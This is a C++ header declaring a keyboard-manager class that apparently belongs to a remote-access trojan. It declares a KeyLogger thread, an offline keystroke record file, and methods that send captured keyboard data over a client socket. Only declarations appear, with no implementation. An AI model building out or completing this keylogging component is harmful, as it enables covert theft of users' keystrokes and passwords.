#pragma once
#include "Manager.h"
class CKeyboardManager : public CManager
{
public:
	CKeyboardManager(CClientSocket* pClient);
	virtual ~CKeyboardManager();
	virtual void OnReceive(LPBYTE lpBuffer, UINT nSize);
	static DWORD WINAPI KeyLogger(PVOID parameter);
	static DWORD WINAPI SendDate(PVOID parameter);

	bool m_bIsWorking;
	HANDLE m_hWorkThread,m_hSendThread;

	DWORD dKeyBoardSize;
	TCHAR	strRecordFile[MAX_PATH];
private:
	int sendStartKeyBoard();
	int sendOfflineRecord(DWORD	dwRead  = 0);
	int sendKeyBoardData(LPBYTE lpData, UINT nSize);

};
